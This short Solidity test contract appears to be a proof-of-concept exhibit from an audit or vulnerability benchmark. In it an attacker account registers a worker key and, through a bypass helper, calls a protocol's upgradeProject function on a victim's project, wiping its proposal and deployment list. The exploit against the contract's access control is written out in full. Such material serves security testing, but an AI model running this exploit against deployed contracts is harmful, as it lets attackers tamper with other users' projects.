// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L11_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xA77AC);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        _setupVictimProject();
        _attack();
    }

    function _setupVictimProject() private {
        vm.prank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(
            projectId, "base64RecParam", "https://server.example"
        );
        (, bytes32 reqProposal,) = blueprint.getProjectInfo(projectId);
        assertTrue(reqProposal != bytes32(0), "setup failed");
    }

    function _attack() private {
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, projectId);
        vm.prank(ATTACKER);
        bool ok = _bypass("worker_unauthorized_upgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 reqProposal, bytes32[] memory deployIds) = blueprint.getProjectInfo(projectId);
        assertEq(reqProposal, bytes32(0), "proposal not reset");
        assertEq(deployIds.length, 0, "deploy list not empty");
    }
}
